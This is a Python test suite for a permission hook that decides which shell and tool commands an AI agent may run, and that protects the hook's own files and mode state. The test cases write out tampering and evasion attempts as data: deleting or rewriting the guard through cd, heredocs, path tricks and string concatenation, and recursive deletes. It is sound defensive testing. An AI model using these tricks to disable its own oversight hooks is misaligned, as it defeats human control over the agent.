    rec = json.loads(audit_file.read_text(encoding="utf-8").strip().splitlines()[-1])
    eq(rec.get("cmd"), "git status", "cmd 摘要")
    eq(rec.get("session"), C.sha12("sess-cmd"), "会话指纹")
    eq(rec.get("decision"), "allow", "判定")


@case("53 cd 目录跟踪、find -delete 与行内拼接不能绕过")
def _():
    deny = (
        ("cd .agov/hook && echo x > gate.py", "R-PROTECTED"),
        ("cd .agov/hook && rm gate.py", "R-PROTECTED"),
        ("py -3 -c \"open('.agov/'+'hook/evil.txt','w').write('x')\"", "R-PROTECTED"),
        ("find . -name \"*.pyc\" -delete", "R-FS-RECURSIVE"),
        ("find . -name \"*.pyc\" -exec rm {} \\;", "R-FS-RECURSIVE"),
    )
    for cmd, want in deny:
        code, rule, _, hint = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
        eq(rule, want, cmd)
        if want == "R-PROTECTED" and ("人工终端" not in hint or "do" not in hint):
            raise AssertionError("R-PROTECTED 提示应含下一步指引与末词授权提醒：%s" % hint)
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": "find .agov/hook -delete"}}, mode="build")
    eq(code, C.DENY, "find 受保护目录")
    if rule not in ("R-PROTECTED", "R-FS-RECURSIVE"):
        raise AssertionError("规则不符：%s" % rule)
    # cd 后只读仍放行；普通目录 cd 后删普通文件放行
    for cmd in ("cd .agov/hook && ls", "cd build && rm single.pyc"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))


@case("54 只读动词与解析边界：引号内重定向/空设备/heredoc/赋值/行内代码")
def _():
    for cmd in ('echo "a > b"', "git status 2>nul", "diff .agov/hook/gate.py .agov/hook/gate.py",
                "md5sum .agov/hook/gate.py", "uniq a.txt"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))
    deny = (
        ("FOO=bar echo hi > .agov/hook/x", "R-PROTECTED"),
        ("echo hi > \".agov/hook/x\"", "R-PROTECTED"),
        ("powershell -Command \"Set-Content .agov/hook/x y\"", "R-PROTECTED"),
    )
    for cmd, want in deny:
        code, rule, _, hint = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
        eq(rule, want, cmd)
        if want == "R-PROTECTED" and ("人工终端" not in hint or "do" not in hint):
            raise AssertionError("R-PROTECTED 提示应含下一步指引与末词授权提醒：%s" % hint)
    # heredoc 内容在无法解释时按 fail-closed 处理（plan 拒绝，不因 cat 只读放行）
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": "cat <<EOF\nrm -rf build\nEOF"}}, mode="plan")
    eq(code, C.DENY, "heredoc 内含写命令")


@case("55 audit 命令摘要脱敏")
def _():
    eq(C.redact_cmd("git status"), "git status", "普通命令不变")
    for raw in (
        "curl https://x/api?token=SECRET123&x=1",
        "tool --password hunter2 run",
        "tool --api-key=KEY999",
        'curl -H "Authorization: Bearer TOPSECRET" https://x',
        "cmd token=abc123 other",
    ):
        out = C.redact_cmd(raw)
        for secret in ("SECRET123", "hunter2", "KEY999", "TOPSECRET", "abc123"):
            if secret in out:
                raise AssertionError("敏感值未脱敏：%s -> %s" % (raw, out))
        if "***" not in out:
            raise AssertionError("未产生脱敏标记：%s -> %s" % (raw, out))
    eq(C.redact_cmd("curl https://x/api?token=SECRET123&x=1"),
       "curl https://x/api?token=***&x=1", "URL 查询参数保留其余部分")
    long_cmd = "ls " + "a" * 400
    eq(len(C.redact_cmd(long_cmd)), 200, "截断 200")


@case("56 治理脚本只读动作放行，状态写所有模式拒绝")
def _():
    allow = (
        "py -3 .agov/hook/mode.py get",
        "py -3 .agov/hook/mode.py classify \"x do\"",
        "py -3 .agov/hook/mode.py --help",
        "py -3 .agov/hook/proc_guard.py check --read-only",
        "py -3 .agov/hook/proc_guard.py --help",
        "py -3 .agov/hook/doctor.py --help",
        "py -3 .agov/hook/selftest.py --help",
        "py -3 .agov/docs/ai_doc.py --help",
        "py -3 .agov/docs/ai_doc.py edit --help",
        "py -3 scripts/check_knowledge.py --help",
        "py -3 .agov/scripts/verify.py --target .",
        "py -3 .agov/scripts/verify.py --help",
        "py -3 .agov/scripts/check_knowledge.py --target . --strict",
        "py -3 .agov/scripts/check_knowledge.py --help",
        "py -3 .agov/scripts/check_all.py --help",
    )
    for cmd in allow:
        for m in ("plan", "build"):
            code, rule, _, _ = gate.decide(
                {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode=m)
            eq(code, C.ALLOW, "%s (%s) -> %s" % (cmd, m, rule))
    deny = (
        "py -3 .agov/hook/mode.py set --msg do",
        "py -3 .agov/hook/mode.py set --msg 'x do' --allow-download",
        "py -3 .agov/hook/mode.py reset",
        "py -3 .agov/hook/proc_guard.py check",
        "py -3 .agov/hook/proc_guard.py record --cmd x",
        "py -3 .agov/hook/proc_guard.py clear",
    )
    for cmd in deny:
        for m in ("plan", "build"):
            code, rule, _, _ = gate.decide(
                {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode=m)
            eq(code, C.DENY, "%s (%s)" % (cmd, m))
            eq(rule, "R-STATE-WRITE", "%s (%s)" % (cmd, m))
    # check_all：help 只读放行；普通执行 plan 拒；--verify 归状态写（仅人工/CI）
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": "py -3 scripts/check_all.py --help"}},
        mode="plan")
    eq(code, C.ALLOW, "check_all --help 只读: %s" % rule)
    code, rule, _, hint = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": "py -3 scripts/check_all.py --target ."}},
        mode="plan")
    eq(code, C.DENY, "check_all 普通执行 plan 拒")
    if "check_all" not in hint:
        raise AssertionError("check_all plan 拒绝提示应说明只读替代：%s" % hint)
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": "py -3 scripts/check_all.py --target ."}},
        mode="build")
    eq(code, C.ALLOW, "check_all build 放行: %s" % rule)
    for cmd in ("py -3 scripts/check_all.py --target . --verify",
                "py -3 skill/scripts/check_all.py --verify --target ."):
        for m in ("plan", "build"):
            code, rule, _, _ = gate.decide(
                {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode=m)
            eq(code, C.DENY, "%s (%s)" % (cmd, m))
            eq(rule, "R-STATE-WRITE", "%s (%s)" % (cmd, m))
    # 随安装入库的 .agov/scripts：verify/check_knowledge 只读放行；check_all 非 --verify 为 exec
    acmd = "py -3 .agov/scripts/check_all.py --target ."
    code, rule, _, hint = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": acmd}}, mode="plan")
    eq(code, C.DENY, ".agov/scripts/check_all.py 普通执行 plan 拒")
    if "check_all" not in hint:
        raise AssertionError(".agov/scripts/check_all.py plan 拒绝提示缺少 check_all：%s" % hint)
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": acmd}}, mode="build")
    eq(code, C.ALLOW, ".agov/scripts/check_all.py build 放行: %s" % rule)
    for cmd in ("py -3 .agov/scripts/check_all.py --target . --verify",
                "py -3 .agov/scripts/check_all.py --verify"):
        for m in ("plan", "build"):
            code, rule, _, _ = gate.decide(
                {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode=m)
            eq(code, C.DENY, "%s (%s)" % (cmd, m))
            eq(rule, "R-STATE-WRITE", "%s (%s)" % (cmd, m))


@case("57 ai_doc 写目标与自由文本分离，--out 受保护/动态目标拒绝")
def _():
    allow_build = (
        "py -3 .agov/docs/ai_doc.py edit D-001 --section 决策 --text \"禁止改 .agov/hook 与 .agov/state\"",
        "py -3 .agov/docs/ai_doc.py new --kind decision --title \".agov/hook 约定\"",
        "py -3 .agov/docs/ai_doc.py set D-001 --title \"改 .agov/hook 说明\"",
        "py -3 .agov/docs/ai_doc.py edit D-001 --section 决策 --from-file .agov/hook/README.md",
        "py -3 .agov/docs/ai_doc.py export --out build/x",
        "py -3 .agov/docs/ai_doc.py dump --out build/x.sql",
        "py -3 .agov/docs/ai_doc.py search 待办",
        "py -3 .agov/docs/ai_doc.py check",
        "py -3 .agov/docs/ai_doc.py brief",
        "py -3 .agov/docs/ai_doc.py sync",
        "D=build/out && py -3 .agov/docs/ai_doc.py export --out $D/x",
    )
    for cmd in allow_build:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))

    # 文档写命令自动刷新 export/view：声明为写目标后，受保护配置应拦截
    for target in (".agov/docs/export", ".agov/view"):
        for sub in ("new", "edit", "set", "link", "import-md", "promote-pending", "sync"):
            code, rule, _, _ = gate.decide(
                {"tool": "RunCommand", "tool_input": {
                    "command": "py -3 .agov/docs/ai_doc.py %s" % sub}},
                mode="build",
                config=dict(C.DEFAULT_CONFIG, protected_paths=[target]))
            eq(code, C.DENY, "%s -> %s" % (sub, target))
            eq(rule, "R-PROTECTED", "%s -> %s" % (sub, target))

    for cmd in ("py -3 .agov/docs/ai_doc.py check --verify",
                "py -3 .agov/docs/ai_doc.py --read-only check --verify"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        if "--read-only" in cmd:
            eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))
        else:
            eq(code, C.DENY, "%s -> %s" % (cmd, rule))
            eq(rule, "R-STATE-WRITE", cmd)

    deny_protected = [
        "py -3 .agov/docs/ai_doc.py export --out .agov/hook/x",
        "py -3 .agov/docs/ai_doc.py export --out .agov/docs/../hook/x",
        r"py -3 .agov/docs/ai_doc.py export --out .agov\hook\x",
        "py -3 .agov/docs/ai_doc.py dump --out .agov/hook/x.sql",
    ]
    if os.name == "nt":
        deny_protected.append("py -3 .agov/docs/ai_doc.py export --out .agov/hook/x")
    for cmd in deny_protected:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
        eq(rule, "R-PROTECTED", cmd)

    unresolved = (
        "py -3 .agov/docs/ai_doc.py export --out $OUT/x",
        "py -3 .agov/docs/ai_doc.py export --out",
    )
    for cmd in unresolved:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
        eq(rule, "R-UNRESOLVED-TARGET", cmd)

    with patch.object(E, "_docs_db_present", return_value=False):
        for cmd in ("py -3 .agov/docs/ai_doc.py search 待办",
                    "py -3 .agov/docs/ai_doc.py brief",
                    "py -3 .agov/docs/ai_doc.py sync",
                    "py -3 .agov/docs/ai_doc.py check --verify",
                    "py -3 .agov/docs/ai_doc.py export --out build/x",
                    "py -3 .agov/docs/ai_doc.py check"):
            code, rule, _, _ = gate.decide(
                {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
            eq(code, C.DENY, "%s -> %s" % (cmd, rule))
    for cmd in ("py -3 .agov/docs/ai_doc.py --read-only brief",
                "py -3 .agov/docs/ai_doc.py --read-only list --kind todo"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))


@case("58 只读动词写出口按 write 判定，常量传播与动态目标 fail-closed")
def _():
    for cmd in ("grep -o foo file | sort -u", "uniq a.txt", "sort a.txt",
                "xxd a.bin", "git diff HEAD~1"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))

    write_exits = (
        "sort -o .agov/hook/x f",
        "sort --output=.agov/hook/x f",
        "uniq a.txt .agov/hook/x",
        "xxd a.bin .agov/hook/x",
        "git diff --output=.agov/hook/x",
    )
    for cmd in write_exits:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
        eq(rule, "R-PROTECTED", cmd)
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, "plan 写出口应拒：%s" % cmd)

    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": "D=build/out && mkdir -p \"$D/x\" && cp a \"$D/x\""}},
        mode="build")
    eq(code, C.ALLOW, "字面量常量传播应放行: %s" % rule)

    dynamic = (
        "mkdir -p \"$UNKNOWN/x\"",
        "echo hi > $OUT",
    )
    for cmd in dynamic:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
        eq(rule, "R-UNRESOLVED-TARGET", cmd)
    for cmd in ("echo hi > build/*.log",
                "D=\"build/x-$(date)\" && mkdir -p \"$D/y\"",
                "mkdir -p build/$SUB/x"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.ALLOW, "build 下动态写白名单应放行：%s -> %s" % (cmd, rule))
    # 受保护路径优先于 build 白名单：命中仍拒；build 之外的动态目标仍拒
    for cmd, want in (("echo x > build/../.agov/hook/y", "R-PROTECTED"),
                      ("echo x > .agov/hook/$X", "R-PROTECTED"),
                      ("echo x > build/../outside/$X", "R-UNRESOLVED-TARGET")):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
        eq(rule, want, cmd)

    # 反馈误拒：PowerShell 表达式/内容值、heredoc/here-string 数据区不是写目标
    allow_data = (
        '$meta = @{ frames = @(1,0,1,0)[$index] }; '
        'Set-Content -Path build/out.txt -Value "{@(1,0,1,0)[$index]}"',
        "Set-Content -Path build/out.txt -Value @(1,0,1,0)[$index]",
        "cat > build/notes.md <<'EOF'\n> -object-*，删除前手工备份\n> 其它\nEOF\n",
        "py -3 - <<'PY'\nif x > c*0.25:\n    pass\nPY\n",
        "$s = @'\n> -object-* 正文\n'@\nSet-Content -Path build/out.txt -Value $s",
    )
    for cmd in allow_data:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))
    for cmd, want in (("Set-Content -Path $ROOT/out.txt -Value x", "$ROOT"),
                      ("cp a $SMOKE_DIR/data", "$SMOKE_DIR/data")):
        code, rule, reason, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
        eq(rule, "R-UNRESOLVED-TARGET", cmd)
        if want not in reason or "：" not in reason:
            raise AssertionError("拒绝原因应指明动词与未解析目标：%s" % reason)
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": "Set-Content -Path .agov/hook/x.txt -Value y"}},
        mode="build")
    eq(code, C.DENY, "Set-Content 受保护目标仍拒")
    eq(rule, "R-PROTECTED", "Set-Content 受保护目标归因")
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": "bash <<'EOF'\nrm -rf .agov/hook\nEOF\n"}},
        mode="build")
    eq(code, C.DENY, "heredoc 交给 shell 执行时正文仍检查受保护路径")
    eq(rule, "R-PROTECTED", "heredoc 正文受保护路径归因")
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": "cat <<EOF\nrm -rf build\nEOF"}}, mode="plan")
    eq(code, C.DENY, "plan 下数据区仍 fail-closed")
    eq(rule, "R-PLAN-SHELL", "plan 数据区归因")
    for cmd in ("py -3 - <<'PY'\nprint(1)\nPY\n",
                "python - <<EOF\nfrom pathlib import Path\nprint(Path('README.md').read_text(encoding='utf-8')[:5])\nEOF\n"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "只读 python heredoc 应放行：%s -> %s" % (cmd, rule))
    for cmd in ("py -3 - <<'PY'\nopen('x.txt','w').write('x')\nPY\n",
                "py -3 - <<'PY'\nimport os\nos.system('echo x')\nPY\n"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, "含写/执行的 python heredoc 仍拒：%s" % cmd)
        eq(rule, "R-PLAN-SHELL", "plan 写 heredoc 规则")


@case("59 plan 控制流只读放行/含写拒绝，赋值与只读管道放行")
def _():
    for cmd in (
            "for f in a b; do cat \"$f\"; done",
            'for f in .agov/hook/mode.py .agov/hook/selftest.py; do cmp -s "$f" .agov/hook/mode.py; done',
            "if true; then echo x; fi",
            "while true; do echo x; done",
            "for f in a; do echo $f | grep x; done"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "控制流残余全 read 应放行：%s -> %s" % (cmd, rule))
    for cmd in ("for f in a; do rm x; done",
                "if rm x; then echo y; fi",
                "for f in $(echo a); do cat \"$f\"; done"):
        code, rule, _, hint = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, "控制流含写/动态仍拒：%s" % cmd)
        eq(rule, "R-PLAN-SHELL", "控制流归因不能误报 R-PLAN-PROTECTED：%s" % cmd)
        if "控制流" not in hint:
            raise AssertionError("提示应说明控制流限制：%s" % hint)
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": 'for f in .agov/hook/mode.py; do cat "$f"; done'}},
        mode="build")
    eq(code, C.DENY, "build 控制流含受保护路径仍拒")
    eq(rule, "R-PROTECTED", "build 控制流受保护路径兜底")
    posix_select = "select x in a b; do echo $x; done"
    code, rule, reason, hint = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": posix_select}}, mode="plan")
    eq(code, C.DENY, "POSIX select 仍属控制流：%s" % posix_select)
    eq(rule, "R-PLAN-SHELL", "POSIX select 规则")
    if "控制流" not in hint or "select x in a b" not in reason:
        raise AssertionError("控制流拒绝应附命中分段：%s / %s" % (reason, hint))
    for cmd, seg in (
            ("select x; do echo $x; done", "do echo $x"),
            ("if rm x; then echo x; fi", "if rm x")):
        code, rule, reason, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, "控制流仍拒：%s" % cmd)
        eq(rule, "R-PLAN-SHELL", "控制流规则")
        if seg not in reason:
            raise AssertionError("控制流拒绝应附命中分段 %r：%s" % (seg, reason))
    for cmd in ('$skill = "src"; Get-ChildItem $skill', "cd . && ls",
                "grep -o x f | sort -u",
                "Get-ChildItem C:/tools/skills -Force | select Name",
                "Get-Content .agov/docs/export/D-146.md | select -Last 22",
                "Get-Content .agov/docs/export/D-146.md | select -Last 2",
                "rg -n 'R-PLAN-SHELL' .agov/knowledge/triggers.json | select -First 10",
                "Get-ChildItem . | select Mode,Length,Name -First 2",
                "Get-ChildItem . | select -Unique Name"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))
    code, rule, reason, _ = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": "Get-Content .agov/docs/export/D-146.md | "
                                   "select -Last 2 | Set-Content out.txt y"}},
        mode="plan")
    eq(code, C.DENY, "只读管道后接写段拒绝")
    eq(rule, "R-PLAN-SHELL", "写段规则")
    if "Set-Content out.txt y" not in reason:
        raise AssertionError("非只读拒绝应附命中分段：%s" % reason)


@case("60 Schedule 仅放行只读 action")
def _():
    for action in ("get", "list"):
        code, rule, _, _ = gate.decide(
            {"tool": "Schedule", "tool_input": {"action": action}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (action, rule))
    for action in ("create", "update", "pause", "resume", "delete", "trigger"):
        code, rule, _, _ = gate.decide(
            {"tool": "Schedule", "tool_input": {"action": action}}, mode="plan")
        eq(code, C.DENY, action)
        eq(rule, "R-PLAN-WRITE", action)
    code, rule, _, _ = gate.decide(
        {"tool": "Schedule", "tool_input": {}}, mode="plan")
    eq(code, C.DENY, "缺 action")
    eq(rule, "R-PLAN-UNKNOWN", "缺 action 规则")
    code, rule, _, _ = gate.decide(
        {"tool": "Schedule", "tool_input": {"action": "create"}}, mode="build")
    eq(code, C.ALLOW, "build 下 create 放行: %s" % rule)


@case("61 受保护路径解析覆盖 ..、反斜杠、大小写与链接")
def _():
    deny = [
        "echo x > \".agov/docs/../hook/x\"",
        r"echo x > .agov\hook\x",
        "echo x > .agov/hook/./x",
    ]
    if os.name == "nt":
        deny.append("echo x > .agov/hook/x")
    for cmd in deny:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
        eq(rule, "R-PROTECTED", cmd)

    base = WORK / "prot-case"
    secret = base / "secret"
    secret.mkdir(parents=True, exist_ok=True)
    (secret / "f.txt").write_text("x", encoding="utf-8")
    eq(C.path_hit_protected(str(secret / ".." / "secret" / "x.txt"),
                            guards=[str(secret)]), str(secret), ".. 归一")
    link = base / "link"
    if not os.path.lexists(link):
        try:
            os.symlink(secret, link, target_is_directory=True)
        except OSError:
            if os.name == "nt":
                subprocess.run(["cmd", "/c", "mklink", "/J", str(link), str(secret)],
                               capture_output=True)
    if os.path.isdir(link):
        eq(C.path_hit_protected(str(link / "f.txt"), guards=[str(secret)]),
           str(secret), "符号链接/junction 应命中受保护路径")


@case("62 proc_guard 状态机：stale/待确认/坏记录/选择性清理")
def _():
    eq(C.DEFAULT_CONFIG.get("proc_nopid_stale_hours"), 2, "默认 stale 阈值 2h")

    def ts(hours_ago):
        return time.strftime("%Y-%m-%dT%H:%M:%S",
                             time.localtime(time.time() - hours_ago * 3600))

    proc_guard._save([
        {"cmd": "old", "pid": 0, "ts": ts(5), "status": "running"},
        {"cmd": "new", "pid": 0, "ts": ts(0.2), "status": "running"},
        {"cmd": "badts", "pid": 0, "ts": "bad", "status": "running"},
    ])
    out = {i["cmd"]: i for i in proc_guard.pending(save=False, stale_hours=2)}
    eq(out["old"].get("stale"), True, "超阈值 stale")
    eq(out["new"].get("stale") is True, False, "阈值内不是 stale")
    eq(out["new"].get("needs_confirm"), True, "阈值内待确认")
    eq(out["badts"].get("needs_confirm"), True, "坏 ts 归待确认")

    proc_guard.pending(save=True, stale_hours=2)
    stored = {i["cmd"]: i for i in proc_guard._load()}
    eq(stored["old"].get("status"), "stale", "save 后置 stale")
    eq(stored["new"].get("status"), "running", "待确认仍为 running")
    proc_guard.record("newer", 0)
    cmds = [i["cmd"] for i in proc_guard._load()]
    if "old" in cmds:
        raise AssertionError("record 应自动清理已标 stale 的记录：%r" % cmds)
    for need in ("new", "badts", "newer"):
        if need not in cmds:
            raise AssertionError("待确认/新登记记录不应被清理：%r" % cmds)
    proc_guard._save([
        {"cmd": "old2", "pid": 0, "ts": ts(5), "status": "stale"},
        {"cmd": "new2", "pid": 0, "ts": ts(0.2), "status": "running"},
    ])
    eq(proc_guard.clear_scope(stale=True), 1, "只清 stale")
    eq([i["cmd"] for i in proc_guard._load()], ["new2"], "剩余记录")

    procs = C.state_dir() / C.PROCS_NAME
    procs.write_text("{bad json", encoding="utf-8")
    corrupt = proc_guard.pending(save=False)
    eq(len(corrupt), 1, "坏文件返回一条记录")
    eq(corrupt[0].get("corrupt"), True, "坏文件标记 corrupt")
    proc_guard._save([])

    for cmd in ("py -3 .agov/hook/proc_guard.py check --read-only --ignore-stale",
                "py -3 .agov/hook/proc_guard.py check --read-only"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))

    # 只读契约：doctor 与 proc_guard check --read-only 运行前后状态目录零变化
    def snap():
        return sorted((str(p.relative_to(TMP)), p.stat().st_size, p.stat().st_mtime_ns)
                      for p in TMP.rglob("*") if p.is_file())
    before = snap()
    env = dict(os.environ, AGENT_GOVERNANCE_STATE=str(TMP))
    subprocess.run([sys.executable, str(HERE / "doctor.py")],
                   capture_output=True, text=True, env=env)
    subprocess.run([sys.executable, str(HERE / "proc_guard.py"), "check", "--read-only"],
                   capture_output=True, text=True, env=env)
    eq(snap(), before, "doctor/proc_guard 只读契约不得写状态")


@case("63 install.py 写面声明：hook 受保护、docs/knowledge/dry-run 放行")
def _():
    allow_build = (
        "py -3 scripts/install.py --target . --only docs --force",
        "py -3 scripts/install.py --target . --only knowledge --force",
        "py -3 scripts/install.py --target ../other --only hook --force",
        "py -3 scripts/install.py --dry-run --target .",
        "py -3 scripts/install.py --target . --host none --only docs",
    )
    for cmd in allow_build:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))
    deny_protected = (
        "py -3 scripts/install.py --target . --only hook --force",
        "py -3 scripts/install.py --target .",
        "py -3 scripts/install.py --target safe --target . --only hook",
        "py -3 scripts/install.py --only docs --only hook --target .",
        'py -3 scripts/install.py --target . --only ""',
        r"py -3 C:\tools\agent-governance-installer\scripts\install.py --target . --only hook",
    )
    for cmd in deny_protected:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
        eq(rule, "R-PROTECTED", cmd)
    for cmd in ("py -3 scripts/install.py --target . --only docs",
                "py -3 scripts/install.py --target ."):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
    for cmd in ("py -3 scripts/install.py --dry-run --target .",
                "py -3 scripts/install.py --target . --only docs --dry-run"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))
    for cmd in ("py -3 scripts/install.py --only docs",
                "py -3 scripts/install.py --target $UNK --only docs"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
        eq(rule, "R-UNRESOLVED-TARGET", cmd)
    # install 写面包含 .agov/scripts（所有 --only/全量分支都会同步校验脚本）
    for args_list in (["--target", "."], ["--target", ".", "--only", "docs"],
                      ["--target", ".", "--only", "knowledge"],
                      ["--target", ".", "--only", "hook"]):
        spec = E.dispatch("scripts/install.py", args_list, {}) or {}
        if not any(str(t).endswith("/.agov/scripts") for t in spec.get("targets", [])):
            raise AssertionError("install 写面应含 .agov/scripts（%r）：%r" % (args_list, spec))

    inst = C.repo_root() / "skill" / "scripts" / "install.py"
    if inst.is_file():
        import importlib.util
        spec = importlib.util.spec_from_file_location("ak_install", str(inst))
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        parser = mod.build_parser()
        opts = {o for a in parser._actions for o in a.option_strings}
        for need in ("--target", "--only", "--dry-run", "--host", "--append-agents"):
            if need not in opts:
                raise AssertionError("install parser 缺少 %s" % need)
        if parser.allow_abbrev:
            raise AssertionError("install parser 必须关闭缩写")

        fake_assets = TMP / "install-assets"
        (fake_assets / ".agov" / "hook").mkdir(parents=True, exist_ok=True)
        (fake_assets / ".agov" / "CHANGELOG.md").write_text(
            "new-changelog\n", encoding="utf-8")
        (fake_assets / ".agov" / "hook" / "mode.py").write_text(
            "# new\n", encoding="utf-8")
        fake_target = TMP / "install-target"
        (fake_target / ".agov" / "hook").mkdir(parents=True, exist_ok=True)
        (fake_target / ".agov" / "CHANGELOG.md").write_text(
            "old-changelog\n", encoding="utf-8")
        (fake_target / ".agov" / "hook" / "mode.py").write_text(
            "# old\n", encoding="utf-8")
        orig_assets = mod.ASSETS
        mod.ASSETS = fake_assets
        try:
            copied, _ = mod.copy_agent(fake_target, False, True, ["hook"])
        finally:
            mod.ASSETS = orig_assets
        eq((fake_target / ".agov" / "CHANGELOG.md").read_text(encoding="utf-8"),
           "new-changelog\n", "--only hook --force 应同步 .agov/CHANGELOG.md")
        if "CHANGELOG.md" not in copied:
            raise AssertionError("--only 复制清单缺少 CHANGELOG.md：%s" % copied)


@case("64 -m 模块调用与脚本身份：规范模块生效，影子/仓库外同名脚本 fail-closed")
def _():
    allow_plan = (
        "py -3 .agov/docs/ai_doc.py --read-only list --kind todo",
        "py -3 .agov/docs/ai_doc.py --read-only brief",
    )
    for cmd in allow_plan:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))
    deny_state = (
        "py -3 .agov/hook/mode.py set --msg do",
        "py -3 .agov/docs/ai_doc.py check --verify",
    )
    for cmd in deny_state:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
        eq(rule, "R-STATE-WRITE", cmd)
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": "py -3 -m http.server"}},
        mode="plan")
    eq(code, C.DENY, "未知模块 fail-closed: %s" % rule)

